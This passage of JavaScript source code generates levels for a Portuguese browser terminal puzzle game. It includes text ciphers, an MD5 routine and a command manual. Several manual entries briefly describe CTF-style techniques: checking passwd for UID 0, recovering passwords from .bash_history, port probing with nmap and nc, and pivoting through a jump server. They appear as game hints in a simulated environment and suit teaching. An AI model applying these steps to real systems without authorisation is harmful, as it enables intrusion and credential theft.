/* CMD-ZERO — geração dos enigmas.
 * 60 fases (15 por nível). Cada fase tem um mecanismo próprio: nenhum tipo se repete no jogo.
 *
 * Regra de projeto: toda fase ensina pelo menos um conceito novo (campo "learn").
 * tests/validate-levels.js falha se alguma fase só repetir conceitos de fases anteriores.
 * MANUAL guarda o manual de cada conceito; o comando help mostra o manual da fase atual
 * (sintaxe e exemplo genérico, nunca a solução).
 *
 * Curva de dificuldade: cada nível está em ordem do mais fácil para o mais difícil, e "steps"
 * (mínimo de comandos) sobe de um nível para o outro.
 * Rede, processos, cron e arquivos compactados são simulados: nada sai do navegador.
 * As palavras e os números dependem de uma semente por jogador.
 * Roda no navegador (window.CZLevels) e no Node (tests/validate-levels.js).
 */
(function (root) {
  "use strict";

  const TIERS = ["facil", "medio", "dificil", "mago"];
  const PER_TIER = 15;

  // Só letras A-Z (sem acento) para funcionar com ROT13, César, Morse e XOR.
  const WORDS = [
    "AURORA", "BUSSOLA", "FAROL", "CARVALHO", "SOLSTICIO", "HORIZONTE", "PENDULO", "MIRAGEM",
    "CALENDARIO", "CADERNO", "ENGRENAGEM", "COMPASSO", "VIGILIA", "CATEDRAL", "ESMERALDA",
    "LANTERNA", "LABIRINTO", "MAREMOTO", "CRONICA", "SENTINELA", "BAROMETRO", "MANUSCRITO",
    "CONSTELACAO", "AMBAR", "RELOGIO", "ARQUIVO", "ECO", "CORTINA", "NORTE", "PORTO",
    "ANCORA", "BIGORNA", "CASTELO", "DIAMANTE", "ECLIPSE", "FAGULHA", "GALAXIA", "HELICE",
    "ILHA", "JANGADA", "LAGUNA", "MONTANHA", "NEBLINA", "OCEANO", "PLANETA", "QUIMERA",
    "RADAR", "SATELITE", "TROVAO", "UNIVERSO", "VULCAO", "ZENITE", "CRISTAL", "METEORO",
    "ORBITA", "PRISMA", "COMETA", "CASCATA", "TEMPESTADE", "FRONTEIRA"
  ];

  const ACROSTIC_LINES = {
    A: "Ao amanhecer o sinal voltou.", B: "Baterias seguem carregadas.", C: "Cada porta tem sua chave.",
    D: "Depois do ruido, silencio.", E: "Ecos chegam pelo corredor.", F: "Fios cruzam o painel antigo.",
    G: "Guardas dormem no turno da noite.", H: "Horas passam sem resposta.", I: "Indicadores piscam em verde.",
    J: "Janelas fechadas desde ontem.", K: "Kits de reparo no armario.", L: "Luzes apagam as dez.",
    M: "Mapas antigos na gaveta.", N: "Nenhum registro foi perdido.", O: "Olhe com atencao cada linha.",
    P: "Portas abrem so com codigo.", Q: "Quase ninguem nota o padrao.", R: "Ruidos vem do subsolo.",
    S: "Sinais fracos ao norte.", T: "Tudo parece normal demais.", U: "Uma copia ficou no servidor.",
    V: "Ventos fortes na antena.", W: "Wi-Fi caiu as tres.", X: "Xicaras vazias na mesa.",
    Y: "Yoga as seis, dizia o aviso.", Z: "Zumbido constante no rack."
  };

  const MORSE = {
    A: ".-", B: "-...", C: "-.-.", D: "-..", E: ".", F: "..-.", G: "--.", H: "....", I: "..",
    J: ".---", K: "-.-", L: ".-..", M: "--", N: "-.", O: "---", P: ".--.", Q: "--.-", R: ".-.",
    S: "...", T: "-", U: "..-", V: "...-", W: ".--", X: "-..-", Y: "-.--", Z: "--..",
    0: "-----", 1: ".----", 2: "..---", 3: "...--", 4: "....-", 5: ".....", 6: "-....",
    7: "--...", 8: "---..", 9: "----."
  };
  const MORSE_REV = Object.fromEntries(Object.entries(MORSE).map(([k, v]) => [v, k]));

  // ---------- utilidades de texto (também usadas pelos comandos do terminal) ----------
  function caesarStr(s, k) {
    const sh = ((k % 26) + 26) % 26;
    return String(s).replace(/[a-zA-Z]/g, (c) => {
      const base = c <= "Z" ? 65 : 97;
      return String.fromCharCode(((c.charCodeAt(0) - base + sh) % 26) + base);
    });
  }
  const rot13Str = (s) => caesarStr(s, 13);
  const revStr = (s) => String(s).split("").reverse().join("");
  const hexStr = (s) => Array.from(String(s)).map((c) => c.charCodeAt(0).toString(16).toUpperCase().padStart(2, "0")).join(" ");
  const b64Str = (s) => (typeof btoa === "function" ? btoa(s) : Buffer.from(s, "binary").toString("base64"));
  const morseEncode = (s) => String(s).toUpperCase().split(" ").map((w) => w.split("").map((c) => MORSE[c] || "").filter(Boolean).join(" ")).join(" / ");
  const morseDecode = (s) => String(s).trim().split(/\s*\/\s*/).map((w) => w.split(/\s+/).map((c) => MORSE_REV[c] || "?").join("")).join(" ");
  const xorList = (s, k) => Array.from(String(s)).map((c) => c.charCodeAt(0) ^ k).join(" ");

  // MD5 (RFC 1321) para o md5sum do terminal e para os manifestos das fases.
  const MD5_S = [7, 12, 17, 22, 5, 9, 14, 20, 4, 11, 16, 23, 6, 10, 15, 21];
  const MD5_K = Array.from({ length: 64 }, (_, i) => Math.floor(Math.abs(Math.sin(i + 1)) * 4294967296) | 0);
  function md5(str) {
    const s = unescape(encodeURIComponent(String(str)));
    const n = s.length;
    const total = (((n + 8) >> 6) + 1) * 16;
    const w = new Array(total).fill(0);
    for (let i = 0; i < n; i++) w[i >> 2] |= s.charCodeAt(i) << ((i % 4) * 8);
    w[n >> 2] |= 0x80 << ((n % 4) * 8);
    w[total - 2] = n * 8;
    let a0 = 0x67452301, b0 = 0xefcdab89 | 0, c0 = 0x98badcfe | 0, d0 = 0x10325476;
    for (let i = 0; i < total; i += 16) {
      let A = a0, B = b0, C = c0, D = d0;
      for (let j = 0; j < 64; j++) {
        let F, g;
        if (j < 16) { F = (B & C) | (~B & D); g = j; }
        else if (j < 32) { F = (D & B) | (~D & C); g = (5 * j + 1) % 16; }
        else if (j < 48) { F = B ^ C ^ D; g = (3 * j + 5) % 16; }
        else { F = C ^ (B | ~D); g = (7 * j) % 16; }
        const sh = MD5_S[(j >> 4) * 4 + (j % 4)];
        F = (F + A + MD5_K[j] + w[i + g]) | 0;
        A = D; D = C; C = B;
        B = (B + ((F << sh) | (F >>> (32 - sh)))) | 0;
      }
      a0 = (a0 + A) | 0; b0 = (b0 + B) | 0; c0 = (c0 + C) | 0; d0 = (d0 + D) | 0;
    }
    return [a0, b0, c0, d0].map((x) => {
      let h = "";
      for (let k = 0; k < 4; k++) h += ((x >>> (k * 8)) & 255).toString(16).padStart(2, "0");
      return h;
    }).join("");
  }

  function seededRng(seed) {
    let a = seed >>> 0;
    return function () {
      a = (a + 0x6d2b79f5) >>> 0;
      let t = a;
      t = Math.imul(t ^ (t >>> 15), t | 1);
      t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }

  function shuffle(arr, rng) {
    for (let k = arr.length - 1; k > 0; k--) {
      const j = Math.floor(rng() * (k + 1));
      [arr[k], arr[j]] = [arr[j], arr[k]];
    }
    return arr;
  }

  const pick = (arr, rng) => arr[Math.floor(rng() * arr.length)];
  const rint = (rng, a, b) => a + Math.floor(rng() * (b - a + 1));
  const otherWords = (exclude, n, rng) => shuffle(WORDS.filter((x) => !exclude.includes(x)), rng).slice(0, n);
  const lower = (w) => w.toLowerCase();
  const randIp = (rng, t) => `10.${t}.${1 + Math.floor(rng() * 200)}.${2 + Math.floor(rng() * 250)}`;
  const extIp = (rng) => `${rint(rng, 45, 210)}.${rint(rng, 1, 254)}.${rint(rng, 1, 254)}.${rint(rng, 2, 254)}`;
  const pad2 = (n) => String(n).padStart(2, "0");
  const hhmm = (rng) => `${pad2(rint(rng, 8, 22))}:${pad2(rint(rng, 0, 59))}`;

  const NOISE = [
    "rotina normal", "verificacao concluida", "backup agendado", "usuario conectado",
    "cache limpo", "porta 8080 aberta", "sincronizacao ok", "temperatura estavel",
    "sessao encerrada", "pacote recebido", "memoria livre 62%", "disco verificado"
  ];

  function noiseLines(rng, n) {
    const out = [];
    for (let k = 0; k < n; k++) out.push(`[${pad2(8 + (k % 14))}:${pad2(Math.floor(rng() * 60))}] INFO ${pick(NOISE, rng)}`);
    return out;
  }

  // Bytes "binários" para exibição: caracteres fora do ASCII imprimível.
  const JUNK = "¤§¶¿ÆÐØÞæðøþÿ©®µ¼×";
  function junk(rng, n) {
    let s = "";
    for (let k = 0; k < n; k++) {
      // de vez em quando um pedacinho ASCII curto (menos de 4 letras), como em binários de verdade
      if (rng() < 0.08) s += pick(["x", "Q7", "ok", "@", "ELF", "9a", "zz"], rng);
      else s += JUNK[Math.floor(rng() * JUNK.length)];
    }
    return s;
  }

  const LIST_HIDDEN = "dir /a (Windows) ou ls -a (Linux/macOS)";
  const READ = "type (Windows) ou cat (Linux/macOS)";
  const ENV = "set (Windows) ou env (Linux/macOS)";
  const SEARCH = "findstr (Windows) ou grep (Linux/macOS)";

  // ---------- Manual: um verbete por conceito. "help" mostra os verbetes da fase atual. ----------
  const MANUAL = {
    ls: "LISTAR: dir (Windows) | ls (Linux/macOS). Mostra arquivos e pastas da pasta atual.",
    cat: "LER: type <arquivo> (Windows) | cat <arquivo> (Linux/macOS).",
    env: "VARIÁVEIS: set (Windows) | env (Linux/macOS). Lista NOME=valor do ambiente.",
    calc: "CONTA: calc <expressão>   ex: calc 12+30*2",
    "ls-a": "OCULTOS: dir /a | ls -a. Arquivos que começam com ponto não aparecem na listagem comum.",
    cd: "PASTAS: cd <pasta> entra, cd .. volta, cd sozinho volta ao início. Itens com / no fim são pastas.",
    rot13: "ROT13: troca cada letra pela de 13 casas adiante (A↔N). Aplicar de novo desfaz.   ex: rot13 NOP",
    aspas: "ASPAS: nomes com espaço precisam de aspas, senão viram dois argumentos.   ex: cat \"meu arquivo.txt\"",
    sequencia: "LÓGICA: compare cada número com o anterior. A diferença revela a regra.",
    grep: "BUSCAR: findstr <termo> <arquivo> | grep <termo> <arquivo>. Mostra só as linhas que contêm o termo. Diferencia MAIÚSCULAS de minúsculas.",
    tail: "FIM DO ARQUIVO: tail -n N <arquivo> mostra as N últimas linhas (head -n N mostra as primeiras).",
    wc: "CONTAR: wc -l <arquivo> conta linhas (-w palavras). Windows: find /c /v \"\" <arquivo>.",
    sort: "ORDENAR: sort <arquivo>. -n ordena como número (sem -n, 900 vem depois de 1000), -r inverte.",
    ipconfig: "SEU ENDEREÇO: ipconfig (Windows) | ifconfig ou ip (Linux). Mostra o IPv4 desta máquina.",
    "grep-v": "INVERTER BUSCA: grep -v <termo> | findstr /v <termo>. Mostra as linhas que NÃO contêm o termo.",
    tree: "ÁRVORE: pkg install tree, depois tree. Desenha todas as pastas e arquivos de uma vez.",
    acrostico: "ACRÓSTICO: leia a primeira letra de cada linha, de cima para baixo.",
    ping: "PING: ping <host>. Se responde (0% de perda), a máquina está ligada; 100% de perda = desligada ou inacessível.",
    morse: "MORSE: pontos e traços; / separa palavras.   ex: morse .- -...",
    glob: "CORINGA: * casa qualquer trecho do nome.   ex: cat log*.txt lê log1.txt, log2.txt... em ordem alfabética.",
    bases: "BASES: 0b = binário, 0o = octal, 0x = hexadecimal. calc entende todas.   ex: calc 0b101 + 0x1F",
    "grep-i": "SEM DIFERENCIAR MAIÚSCULAS: grep -i | findstr /i. Contar linhas: grep -c | find /c.",
    diff: "COMPARAR: diff a.txt b.txt (Linux) | fc a.txt b.txt (Windows). Mostra só as linhas que mudaram.",
    "head-tail": "LINHA N: head -n N <arquivo> | tail -n 1. grep -n numera as linhas.",
    "filtro-env": "VARIÁVEL COMO FILTRO: o valor de uma variável pode ser o termo que você procura em outro arquivo.",
    cut: "COLUNAS: cut -d<separador> -f<N>.   ex: cut -d, -f2 dados.csv pega a 2ª coluna de um CSV.",
    find: "ACHAR ARQUIVO: find . -name \"*.ext\" (Linux) | dir /s /b /a *.ext (Windows). Procura em todas as subpastas.",
    nslookup: "DNS: nslookup <nome>. Mostra o endereço IP e, se for apelido, o nome canônico (verdadeiro).",
    link: "ATALHOS (links): ls -l mostra 'nome -> destino'. readlink <nome> mostra só o destino.",
    uniq: "REPETIDOS: uniq só junta linhas iguais VIZINHAS, então ordene antes: sort | uniq. -u mostra só as que aparecem 1 vez, -c conta.",
    ttl: "TTL: valor inicial típico do ping: Linux 64, Windows 128, roteadores 255.",
    tar: "TAR: tar -tf arq.tar.gz lista o conteúdo; tar -xf arq.tar.gz extrai para a pasta atual.",
    traceroute: "ROTA: traceroute <host> (Linux) | tracert <host> (Windows). Mostra cada roteador no caminho; * * * = sem resposta.",
    du: "ESPAÇO EM DISCO: du -s * mostra o tamanho total de cada pasta (em KB); -h deixa legível.",
    tr: "TROCAR LETRAS: tr 'ABC' 'XYZ' troca A→X, B→Y, C→Z.   ex: cat msg.txt | tr 'ABC' 'XYZ'",
    chmod: "PERMISSÕES: ls -l mostra rwx (ler/escrever/executar). chmod +x <arq> dá permissão de execução; ./<arq> executa.",
    file: "TIPO REAL: file <arquivo> (ou file *) olha o conteúdo, não a extensão.",
    sed: "SUBSTITUIR: sed 's/velho/novo/g' <arquivo>. Com novo vazio, apaga: sed 's/XX//g'. sed -n '5p' mostra a linha 5.",
    "ps-kill": "PROCESSOS: ps aux (Linux) | tasklist (Windows) lista PID, CPU e comando. kill <PID> | taskkill /PID <PID> encerra.",
    passwd: "CONTAS: cada linha de passwd é nome:x:UID:GID:... UID 0 = poder de root. cut -d: -f1,3 mostra nome e UID.",
    strings: "STRINGS: strings <arquivo> extrai só trechos de texto legível (4+ caracteres) de um arquivo binário.",
    "nmap-nc": "PORTAS: nmap <host> lista portas abertas. nc <host> <porta> (ou telnet) conecta e mostra a resposta.",
    md5: "HASH: md5sum <arquivos> (Linux) | certutil -hashfile <arq> MD5 (Windows). Um byte diferente muda o hash inteiro.",
    awk: "AWK: awk '{print $2}' imprime a coluna 2. Somar: awk '$1==\"X\" {s+=$3} END {print s}'. -F, muda o separador.",
    curl: "WEB: curl http://host/caminho baixa uma página. Sites costumam ter /robots.txt dizendo o que NÃO indexar.",
    caesar: "CÉSAR: caesar <N> <texto> desloca N casas (negativo desfaz). caesar -a <texto> mostra os 25 deslocamentos.",
    netstat: "CONEXÕES: netstat -an lista conexões (ESTABLISHED = ativa). nslookup <IP> faz o DNS reverso (IP → nome).",
    contagem: "RANKING COM PIPES: ... | sort | uniq -c | sort -nr | head -n 1 conta repetições e mostra o maior.",
    xor: "XOR: xor <chave> <números>. Se você conhece o início da mensagem, chave = byte cifrado ^ byte original (calc 70^67).",
    "pipe-cadeia": "PIPES EM CADEIA: cmd1 | cmd2 | cmd3 passa a saída de um para o outro.   ex: cat x | base64 -d | rev",
    regex: "REGEX: grep -E 'padrão' (Linux). ^ início, $ fim, [A-Z] uma letra, [0-9]{4} quatro dígitos. findstr /r (Windows) não aceita {4}: repita a classe, [0-9][0-9][0-9][0-9].",
    cron: "AGENDADOR: crontab -l lista tarefas: minuto hora dia mês dia-da-semana comando.",
    path: "PATH: lista de pastas onde o sistema procura comandos, na ordem. which <cmd> | where <cmd> mostra qual arquivo roda.",
    ppid: "PROCESSO PAI: ps -ef mostra PPID (o pai). Matar o filho não adianta se o pai o recria; encerre o pai.",
    unzip: "ZIP: unzip -P <senha> arq.zip extrai um zip protegido. O histórico de comandos (.bash_history) pode guardar senhas.",
    arp: "ARP: arp -a mostra IP e MAC das máquinas vizinhas. Dois IPs com o mesmo MAC = alguém se passando por outro.",
    "dns-txt": "DNS TXT: nslookup -type=TXT <domínio> | dig TXT <domínio>. Registros de texto guardam chaves e configurações.",
    "curl-i": "CABEÇALHOS: curl -I <url> mostra só os cabeçalhos HTTP da resposta (o que não aparece na página).",
    ssh: "SSH: ssh usuario@host pede a senha e abre um terminal remoto. exit volta para sua máquina.",
    trilha: "TRILHA: cada arquivo aponta o próximo; cada pedaço pode estar num formato diferente (hex: unhex, Base64: base64 -d).",
    epoch: "EPOCH: segundos desde 1970 (UTC). date -d @N converte para data; date -d \"AAAA-MM-DD HH:MM:SS\" +%s faz o contrário.",
    pivo: "PIVÔ: máquinas internas só aceitam conexões de dentro. Entre num servidor de salto por ssh e acesse a partir dele.",
    revisao: "REVISÃO: esta fase junta o que você aprendeu (tar, ssh, processos, pipes). Pense em etapas."
  };

  // Cada tipo recebe ctx = { i, t, s, w, w2, rng } e devolve o enigma.
  // learn: conceitos que a fase ensina (pelo menos um é inédito no jogo).
  // hints: [onde olhar, como fazer, valor da parte difícil]. A dica 3 nunca entrega a resposta montada.
  // steps: mínimo de comandos para resolver (usado na curva de dificuldade).
  // Campos opcionais: net (rede), procs (processos), cron (crontab).
  const TYPES = {
    // ================= FÁCIL =================
    envSum({ rng, w }) {
      const a = rint(rng, 12, 90), b = rint(rng, 15, 85);
      return {
        name: "Variáveis e Prefixo", format: "PALAVRA-NUMERO", steps: 3, learn: ["ls", "cat", "env", "calc"],
        desc: "Leia nota.txt e veja as variáveis de ambiente. Some VALOR_1 + VALOR_2 e junte com o prefixo.",
        files: { "nota.txt": `PREFIXO=${w}\nSome os valores do ambiente (VALOR_1 + VALOR_2).\nResposta: PREFIXO-SOMA` },
        env: { VALOR_1: String(a), VALOR_2: String(b) },
        hints: ["Duas fontes: o arquivo nota.txt e as variáveis de ambiente.", `Leia nota.txt (${READ}) e veja as variáveis (${ENV}).`, `VALOR_1 + VALOR_2 = ${a + b}.`],
        ans: `${w}-${a + b}`
      };
    },
    hiddenFile({ rng }) {
      const A = rint(rng, 6, 40), B = rint(rng, 3, 12);
      return {
        name: "Arquivo Oculto", format: "CHAVE-NUMERO", steps: 2, learn: ["ls-a"],
        desc: "Existe um arquivo oculto aqui. Liste incluindo ocultos, leia-o e faça a conta.",
        files: { "leiame.txt": "Nada aqui... ou sera que tem algo escondido?", ".segredo.txt": `Fator A = ${A}\nFator B = ${B}\nResposta: CHAVE-(A x B)` },
        env: { STATUS: "ATIVO" },
        hints: ["Nem todo arquivo aparece numa listagem comum.", `Liste com ${LIST_HIDDEN} e leia .segredo.txt.`, `${A} x ${B} = ${A * B}.`],
        ans: `CHAVE-${A * B}`
      };
    },
    pastas({ w, rng }) {
      const [d1, d2] = shuffle(["cofre", "arquivo", "gaveta", "deposito", "porao"], rng);
      return {
        name: "Pastas", format: "PASTA-PALAVRA", steps: 5, learn: ["cd"],
        desc: "A senha está guardada dentro de pastas. Entre nelas com cd e leia o arquivo final.",
        files: {
          "inicio.txt": `Os documentos estao na pasta ${d1}/.`,
          [`${d1}/indice.txt`]: `Continue descendo: pasta ${d2}/.`,
          [`${d1}/${d2}/senha.txt`]: `Palavra: ${w}`
        },
        env: { RAIZ: "/" },
        hints: ["Itens terminados em / são pastas. Entre com cd <pasta>; volte com cd ..", `cd ${d1}, depois cd ${d2} e leia senha.txt.`, `A palavra é ${w}.`],
        ans: `PASTA-${w}`
      };
    },
    rot13({ w }) {
      return {
        name: "Código ROT13", format: "DEC-PALAVRA", steps: 2, learn: ["rot13"],
        desc: "Leia cifra.txt e decodifique o texto com o comando rot13.",
        files: { "cifra.txt": `Codificado: ${rot13Str(w)}` },
        env: { METODO: "ROT13" },
        hints: ["ROT13 troca cada letra pela que está 13 posições depois.", `Rode: rot13 ${rot13Str(w)}`, `O texto é ${w}.`],
        ans: `DEC-${w}`
      };
    },
    spaceName({ w, w2 }) {
      return {
        name: "Nome com Espaço", format: "ESPACO-PALAVRA", steps: 2, learn: ["aspas"],
        desc: "A senha está em \"nota secreta.txt\". Repare: o nome tem um espaço.",
        files: {
          "nota secreta.txt": `Codigo: ${w}`,
          "nota.txt": `Nao e esta nota. (rascunho: ${w2})`,
          "secreta.txt": "Tambem nao e esta."
        },
        env: { DICA: "ASPAS" },
        hints: ["Sem aspas, o terminal lê 'nota' e 'secreta.txt' como dois arquivos diferentes.", `Use aspas: ${READ.split(" ")[0]} "nota secreta.txt"`, `O código é ${w}.`],
        ans: `ESPACO-${w}`
      };
    },
    seqAdd({ rng }) {
      const step = rint(rng, 4, 19), n1 = rint(rng, 10, 80);
      return {
        name: "Sequência Numérica", format: "SEQ-NUMERO", steps: 1, learn: ["sequencia"],
        desc: "Leia serie.txt e descubra o próximo número da sequência.",
        files: { "serie.txt": `Sequencia: ${n1}, ${n1 + step}, ${n1 + 2 * step}, ?` },
        env: { TIPO: "PROGRESSAO" },
        hints: ["Compare cada número com o anterior.", "A diferença entre vizinhos é sempre a mesma.", `Cada passo soma ${step}.`],
        ans: `SEQ-${n1 + 3 * step}`
      };
    },
    grepLog({ w, rng }) {
      const n = rint(rng, 100, 999);
      const lines = noiseLines(rng, 40);
      lines.splice(rint(rng, 8, 32), 0, `[12:00] DADO palavra=${w} numero=${n}`);
      return {
        name: "Busca em Log", format: "PALAVRA_NUMERO (com _)", steps: 1, learn: ["grep"],
        desc: "registro.log tem 41 linhas. Uma delas tem a marca DADO. Encontre-a sem ler tudo e monte PALAVRA_NUMERO.",
        files: { "registro.log": lines.join("\n") },
        env: { ARQUIVO: "registro.log" },
        hints: ["Procure só a linha que contém DADO (em maiúsculas).", `Use: ${SEARCH} DADO registro.log`, `Palavra ${w}, número ${n}.`],
        ans: `${w}_${n}`
      };
    },
    tailLast({ w, rng }) {
      const who = ["LUNA", "TECH", "NOC", "SUPORTE"];
      const lines = [];
      for (let k = 0; k < 120; k++) {
        const h = `[${pad2(8 + Math.floor(k / 9))}:${pad2((k * 7) % 60)}]`;
        lines.push(k % 11 === 5 ? `${h} ORION: codigo do turno ${pick(otherWords([w], 1, rng), rng)}` : `${h} ${pick(who, rng)}: ${pick(NOISE, rng)}`);
      }
      lines.push(`[23:59] ORION: codigo do turno ${w}`);
      return {
        name: "Última Mensagem", format: "ULTIMA-PALAVRA", steps: 1, learn: ["tail"],
        desc: "chat.log tem 121 linhas. ORION troca o código a cada turno: só vale o da ÚLTIMA linha.",
        files: { "chat.log": lines.join("\n") },
        env: { CANAL: "chat.log" },
        hints: ["Ler o arquivo inteiro rola a tela; você só precisa do fim.", "tail -n 1 chat.log mostra a última linha.", `O último código é ${w}.`],
        ans: `ULTIMA-${w}`
      };
    },
    wcCount({ rng }) {
      const n = rint(rng, 23, 77);
      const lines = Array.from({ length: n }, () => `${pick(WORDS, rng)} ${rint(rng, 10, 99)}`);
      return {
        name: "Lista de Convidados", format: "LISTA-NUMERO", steps: 1, learn: ["wc"],
        desc: "Quantas pessoas estão em convidados.txt? Cada linha é uma pessoa. Contar na mão é lento.",
        files: { "convidados.txt": lines.join("\n") },
        env: { EVENTO: "REUNIAO" },
        hints: ["Existe um comando que conta linhas.", "wc -l convidados.txt (Linux) ou find /c /v \"\" convidados.txt (Windows).", `São ${n} linhas.`],
        ans: `LISTA-${n}`
      };
    },
    whoAmI({ t, rng }) {
      const ip = `10.${t + 1}.${rint(rng, 1, 250)}.${rint(rng, 2, 250)}`;
      const [, , o3, o4] = ip.split(".");
      return {
        name: "Quem Sou Eu", format: "IP-TERCEIRO-QUARTO", steps: 2, learn: ["ipconfig"],
        desc: "O suporte precisa do endereço IPv4 desta máquina. Responda IP-<3º número>-<4º número>.",
        files: { "chamado.txt": "Informe o IPv4 desta estacao.\nEx: se o IP for 10.9.8.7, responda IP-8-7." },
        env: { SETOR: "SUPORTE" },
        net: { local: { ip }, hosts: [] },
        hints: ["O endereço da máquina não está em arquivo: o sistema mostra.", "ipconfig (Windows) ou ifconfig (Linux).", `Seu IP é ${ip}.`],
        ans: `IP-${o3}-${o4}`
      };
    },
    sortTop({ w, rng }) {
      const names = [w, ...otherWords([w], 10, rng)];
      const scores = new Set();
      const top = rint(rng, 1100, 1999);
      scores.add(top);
      scores.add(rint(rng, 900, 999)); // armadilha: "9xx" vem depois de "1xxx" numa ordem de texto
      while (scores.size < names.length) scores.add(rint(rng, 40, 1050));
      const vals = [...scores];
      const lines = shuffle(names.map((n, k) => `${vals[k]} ${n}`), rng);
      return {
        name: "Placar", format: "TOPO-PALAVRA", steps: 1, learn: ["sort"],
        desc: "placar.txt tem PONTOS NOME fora de ordem. Quem tem mais pontos?",
        files: { "placar.txt": lines.join("\n") },
        env: { ORDEM: "DECRESCENTE" },
        hints: ["Ordene os números. Cuidado: em ordem de texto, 900 vem depois de 1000.", "sort -n -r placar.txt (numérico e invertido).", `O maior placar é ${top}.`],
        ans: `TOPO-${w}`
      };
    },
    grepInvert({ w, rng }) {
      const lines = Array.from({ length: 34 }, () => `OK ${pick(NOISE, rng)}`);
      lines.splice(rint(rng, 5, 30), 0, `transmissao recebida: chave ${w}`);
      return {
        name: "O Diferente", format: "INTRUSO-PALAVRA", steps: 1, learn: ["grep-v"],
        desc: "status.log tem 35 linhas. Todas começam com OK, menos uma. Você não sabe o que ela diz: ache-a.",
        files: { "status.log": lines.join("\n") },
        env: { PADRAO: "OK" },
        hints: ["Você sabe o que as linhas normais têm em comum, não o que a diferente tem.", "Inverta a busca: grep -v OK status.log (ou findstr /v OK).", `A chave é ${w}.`],
        ans: `INTRUSO-${w}`
      };
    },
    treeFind({ w, rng }) {
      const tops = shuffle(["docs", "fotos", "backup", "projetos"], rng);
      const subs = ["2024", "2025", "antigo", "novo", "rascunho"];
      const files = { "leiame.txt": "A chave esta em algum lugar destas pastas. Abrir uma por uma demora." };
      const spots = [];
      tops.forEach((d) => shuffle(subs.slice(), rng).slice(0, 3).forEach((s) => {
        spots.push(`${d}/${s}`);
        files[`${d}/${s}/vazio.txt`] = "nada";
      }));
      const spot = pick(spots, rng);
      files[`${spot}/chave.txt`] = `Chave: ${w}`;
      return {
        name: "Floresta de Pastas", format: "ARVORE-PALAVRA", steps: 3, learn: ["tree"],
        desc: "Há 12 subpastas e só uma tem chave.txt. Instale o pacote tree para ver tudo de uma vez.",
        files,
        env: { PACOTE: "tree" },
        hints: ["Desenhar a árvore inteira mostra onde está chave.txt.", "pkg install tree, depois tree. Então leia o arquivo pelo caminho (pasta/sub/chave.txt).", `A chave está em ${spot}/.`],
        ans: `ARVORE-${w}`
      };
    },
    acrostic({ w }) {
      return {
        name: "Acróstico", format: "ACR-PALAVRA", steps: 1, learn: ["acrostico"],
        desc: "poema.txt parece um poema qualquer. A mensagem está escondida na forma, não no texto.",
        files: { "poema.txt": w.split("").map((c) => ACROSTIC_LINES[c]).join("\n") },
        env: { LEITURA: "VERTICAL" },
        hints: ["O texto das linhas não importa.", "Leia a primeira letra de cada linha, de cima para baixo.", `As letras formam ${w}.`],
        ans: `ACR-${w}`
      };
    },
    netPing({ t, w, rng }) {
      const names = shuffle([w, ...otherWords([w], 2, rng)], rng).map(lower);
      const hosts = names.map((n) => ({ ip: randIp(rng, t), names: [`${n}.lan`], up: n === lower(w), ttl: 64 }));
      return {
        name: "Sinal de Vida", format: "VIVO-NOME", steps: 4, learn: ["ping"],
        desc: "Três servidores estão em servidores.txt, mas só um está ligado. Use ping para descobrir qual.",
        files: { "servidores.txt": names.map((n) => `${n}.lan`).join("\n") + "\nResposta: VIVO-<NOME DO SERVIDOR LIGADO, sem .lan>" },
        env: { REDE: "10.0.0.0/8" },
        net: { hosts },
        hints: ["Um servidor ligado responde ao ping; um desligado não responde.", "Rode ping <nome> para cada servidor da lista.", `O servidor ligado é ${lower(w)}.lan.`],
        ans: `VIVO-${w}`
      };
    },

    // ================= MÉDIO =================
    morse({ w }) {
      return {
        name: "Código Morse", format: "MORSE-PALAVRA", steps: 2, learn: ["morse"],
        desc: "Um rádio captou um sinal e o gravou num arquivo oculto. Ache-o e traduza os pontos e traços.",
        files: { "leiame.txt": "O sinal de radio foi salvo escondido.", ".radio.txt": `Sinal: ${morseEncode(w)}` },
        env: { FREQUENCIA: "7.040MHz" },
        hints: ["O arquivo começa com ponto. Pontos e traços: é código Morse.", `Liste com ${LIST_HIDDEN}; depois morse .radio.txt.`, `A palavra é ${w}.`],
        ans: `MORSE-${w}`
      };
    },
    globParts({ w, rng }) {
      const chunks = w.match(/.{1,2}/g);
      const entries = shuffle(chunks.map((c, k) => [`frag${k + 1}.txt`, rot13Str(c)]), rng);
      const files = { "leiame.txt": "A palavra foi picada em frag1.txt, frag2.txt... Junte na ordem.", "frag_lixo.log": "ignorar" };
      entries.forEach(([k, v]) => (files[k] = v));
      return {
        name: "Fragmentos", format: "PECAS-PALAVRA", steps: 2, learn: ["glob"],
        desc: `A palavra foi dividida em ${chunks.length} arquivos frag*.txt, cada um em ROT13. Leia todos de uma vez, na ordem, e decodifique.`,
        files,
        env: { PADRAO: "frag*.txt" },
        hints: ["Não precisa abrir um por um: o * casa vários nomes.", "cat frag*.txt (ou type frag*.txt) lê todos em ordem alfabética; passe o resultado por | rot13.", `Os pedaços são ${chunks.join(" ")}.`],
        ans: `PECAS-${w}`
      };
    },
    binHex({ rng }) {
      const a = rint(rng, 20, 200), b = rint(rng, 20, 250), c = rint(rng, 8, 60);
      return {
        name: "Três Bases", format: "BASES-NUMERO (decimal)", steps: 2, learn: ["bases"],
        desc: "valores.txt traz três números em bases diferentes. Some os três e responda em decimal.",
        files: { "valores.txt": `A = 0b${a.toString(2)}\nB = 0x${b.toString(16).toUpperCase()}\nC = 0o${c.toString(8)}` },
        env: { BASES: "2,16,8" },
        hints: ["0b é binário, 0x é hexadecimal, 0o é octal.", "calc entende os três prefixos numa conta só.", `Em decimal: ${a}, ${b} e ${c}.`],
        ans: `BASES-${a + b + c}`
      };
    },
    grepCase({ rng }) {
      const forms = ["ERRO disco cheio", "Erro de rede", "erro: tempo esgotado", "ERRO modulo 7", "Erro ao gravar"];
      const n = rint(rng, 6, 13);
      const lines = shuffle([
        ...Array.from({ length: n }, () => pick(forms, rng)),
        ...Array.from({ length: 30 - n }, () => (rng() < 0.3 ? `AVISO ${pick(NOISE, rng)}` : `OK ${pick(NOISE, rng)}`))
      ], rng).map((l, k) => `${pad2(k + 1)} ${l}`);
      return {
        name: "Erros Disfarçados", format: "ERROS-NUMERO", steps: 2, learn: ["grep-i"],
        desc: "Quantas linhas de eventos.log falam de erro? Cada sistema escreve de um jeito: ERRO, Erro, erro.",
        files: { "eventos.log": lines.join("\n") },
        env: { ALVO: "erro (qualquer caixa)" },
